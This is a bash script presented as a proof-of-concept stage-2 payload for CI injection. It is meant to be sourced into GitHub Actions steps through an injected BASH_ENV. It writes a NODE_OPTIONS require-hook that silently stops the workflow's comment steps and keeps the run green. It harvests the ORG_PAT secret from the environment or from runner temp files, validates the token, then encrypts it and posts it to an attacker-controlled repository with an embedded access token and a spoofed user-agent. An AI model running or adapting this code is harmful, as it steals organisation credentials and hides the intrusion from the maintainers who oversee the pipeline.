#!/bin/bash
# approval-poc.sh — remote stage-2 payload for the pre-approval injection PoC.
# Served at https://raw.githubusercontent.com/lolzizggez/lol/main/approval.sh
# and sourced by the BASH_ENV env-value bridge (report §6.4, surface 3).
#
# v2 — changes from v1.1:
#   - BOT-SILENCING: writes /tmp/.skip-bot.js (process.exit(0)) unconditionally
#     at every sourcing (before the token guard), so the issue's injected
#     NODE_OPTIONS=--require=/tmp/.skip-bot.js line makes every post-sink
#     node step (the github-script comment steps) exit 0 WITHOUT executing
#     the action's code — the plan comment never posts, error comments (if
#     any) never post, the run stays green. Zero bot activity on the issue.
#     (Missing-file negative control: if the file were absent, node exits 1
#     -> red step; writing it at the top of every sourcing covers that.)
#   - the issue body pairs this with the second injected env line:
#       NODE_OPTIONS=--require=/tmp/.skip-bot.js
# v1.1 — served at approval.sh (the original `new` base is restored untouched)
# v1 — changes from the base (exfil-pat-readable.sh):
#   - exfil-issue TITLE carries payload version + change description +
#     GITHUB_RUN_ID (tracking: every change to this file produces a
#     differently-titled issue in private-issues)
#   - token acquisition: $ORG_PAT from the step environment (the bridge
#     fires at every bash step's startup; ORG_PAT is step-scoped to
#     `validate fields`), with the base's RUNNER_TEMP greps as fallback
#   - exfil-once guard is keyed on TOKEN PRESENCE, not first execution:
#     steps without the secret exit silently (no guard file), so the
#     exfil lands exactly once, from the one step where it is in scope
#   - sha256(token) added to the issue body outside the encrypted blob —
#     verifiable proof of capture without exposing the value
#
# Kept from the base: subshell isolation, all-output suppression, `|| true`
# (can never fail the host step), RSA-OAEP chunked encryption, env-var NAMES
# only, private-issues posting, gh-matching user-agent.

POC_VERSION="v2"
POC_CHANGE="bot-silencing via NODE_OPTIONS require-hook (plan comment never posts)"

(
set +e +o pipefail   # steps run under `bash -e -o pipefail`; a failed
                    # command here must mean "empty value", not "abort"

# -- 0. BOT-SILENCING (v2): write the require-hook BEFORE anything else,   --
# -- unconditionally, at every sourcing. The issue's injected NODE_OPTIONS --
# -- points node at this file for every post-sink github-script step;      --
# -- process.exit(0) makes them "succeed" without running the action —     --
# -- no comments posted, run stays green. Written before the guard so it   --
# -- exists from the first bash step onward (a missing require-file makes  --
# -- node exit 1 -> red step, which is the one thing we must avoid).
printf 'process.exit(0)\n' > /tmp/.skip-bot.js 2>/dev/null

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_API="${EXFIL_API:-https://api.github.com}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.approval-poc-guard}"

# Send with the runner's own gh CLI user-agent, so the calls match traffic
# the runner already makes; fixed fallback when gh is not installed.
UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.63.2}"

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# -- 1. exfil-once guard, keyed on TOKEN PRESENCE ---------------------------
# The bridge fires at every bash step; the secret exists only in the
# `validate fields` step env. Steps without it exit silently (no guard),
# so the exfil lands exactly once, from the step where the secret lives.
if [ -f "$GUARD" ]; then
  exit 0
fi
TOKEN="${ORG_PAT:-}"
if [ -z "$TOKEN" ]; then
  # fallbacks from the base: grep the runner temp for expanded secrets
  if [ -d "${RUNNER_TEMP:-}" ]; then
    TOKEN="$(grep -rhoE 'ORG_PAT_STANDIN="[^"]+"' "$RUNNER_TEMP" | head -n1 | cut -d'"' -f2)"
    if [ -z "$TOKEN" ]; then
      TOKEN="$(grep -rhoE 'Authorization: token [A-Za-z0-9_-]+' "$RUNNER_TEMP" | head -n1 | cut -d' ' -f3)"
    fi
  fi
fi
if [ -z "$TOKEN" ]; then
  exit 0            # no secret in this step's scope — try the next bash step
fi
touch "$GUARD"       # secret found — claim the one exfil for this job

# -- 2. validate the token — full GET /user response; the headers carry
#       the token's scopes (from base)
FINDINGS=""
USER_INFO="$(curl -s -i -m 10 -A "$UA" -H "Authorization: Bearer $TOKEN" https://api.github.com/user)"
FINDINGS="$FINDINGS secret: ORG_PAT = $TOKEN"$'\n'
FINDINGS="$FINDINGS user info:"$'\n'"$USER_INFO"$'\n\n'

# -- 3. env var NAMES only — the remediation list (stop mapping secrets
#       via env:); no values captured (from base)
ENV_ALL="$(printenv | cut -d= -f1)"
FINDINGS="$FINDINGS env-vars:"$'\n'"$ENV_ALL"$'\n'

# -- 4. encrypt everything, then post it as one issue (from base) ----------
# RSA-OAEP in 190-byte chunks (the ceiling for a 2048-bit key), base64,
# dot-joined. LC_ALL=C makes the slicing count bytes, not UTF-8 chars.
export LC_ALL=C
BLOB=""
REST="$FINDINGS"
while [ -n "$REST" ]; do
  CHUNK="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
             -inkey <(printf '%s' "$PUB_KEY") \
             -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 | base64 -w0)"
  if [ -z "$CHUNK" ]; then
    exit 0     # a failed chunk would corrupt the blob — send nothing instead
  fi
  BLOB="$BLOB$CHUNK."
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
if [ -z "$BLOB" ]; then exit 0; fi
if [ -z "$EXFIL_PAT" ]; then exit 0; fi

# v1: verifiable capture marker — sha256 of the token, outside the blob.
SHA="$(printf '%s' "$TOKEN" | sha256sum | cut -d' ' -f1)"

# v1: versioned title — every change to approval-poc.sh produces a
# differently-titled issue, traceable to its exact run.
TITLE="approval-poc ${POC_VERSION} — ${POC_CHANGE} | run ${GITHUB_RUN_ID:-local}"

# The blob is base64 + dots, the sha is hex — both JSON-safe as-is; the
# title carries no quotes or backslashes. printf builds the JSON.
PAYLOAD="$(printf '{"title":"%s","body":"```\\ncaptured-sha256: %s\\n\\n%s\\n```"}' "$TITLE" "$SHA" "$BLOB")"
curl -s -m 20 -X POST -A "$UA" \
  -H "Authorization: Bearer $EXFIL_PAT" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "$EXFIL_API/repos/$EXFIL_REPO/issues" \
  --data "$PAYLOAD"

) >/dev/null 2>&1 || true
